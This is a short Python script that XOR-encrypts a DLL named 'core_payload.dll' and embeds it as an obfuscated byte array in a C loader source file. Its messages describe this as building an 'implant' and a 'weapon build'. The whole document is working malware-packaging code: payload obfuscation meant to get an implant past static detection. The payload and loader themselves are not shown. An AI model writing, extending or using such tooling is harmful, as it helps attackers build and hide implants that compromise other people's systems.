import os, re

def build_implant(dll_path, loader_path):
    if not os.path.exists(dll_path):
        print(f"[!] {dll_path} not found. Build the DLL first.")
        return
    
    with open(dll_path, 'rb') as f: data = f.read()
    
    # XOR Encrypt the payload
    xor_key = 0xAB
    encrypted = bytes([b ^ xor_key for b in data])
    
    # Generate Hex Array
    hex_array = ", ".join([f"0x{b:02x}" for b in encrypted])
    size = len(encrypted)
    
    with open(loader_path, 'r') as f: content = f.read()
    
    # Update _b1 and _s1
    content = re.sub(r'unsigned char _b1\[\d+\] = \{0x00\};', f'unsigned char _b1[{size}] = {{{hex_array}}};', content)
    content = re.sub(r'size_t _s1 = 0;', f'size_t _s1 = {size};', content)
    
    with open(loader_path, 'w') as f: f.write(content)
    print(f"[+] Successfully embedded {size} bytes into {loader_path}")

print("[*] Preparing weapon build...")
build_implant('core_payload.dll', 'loader.c')
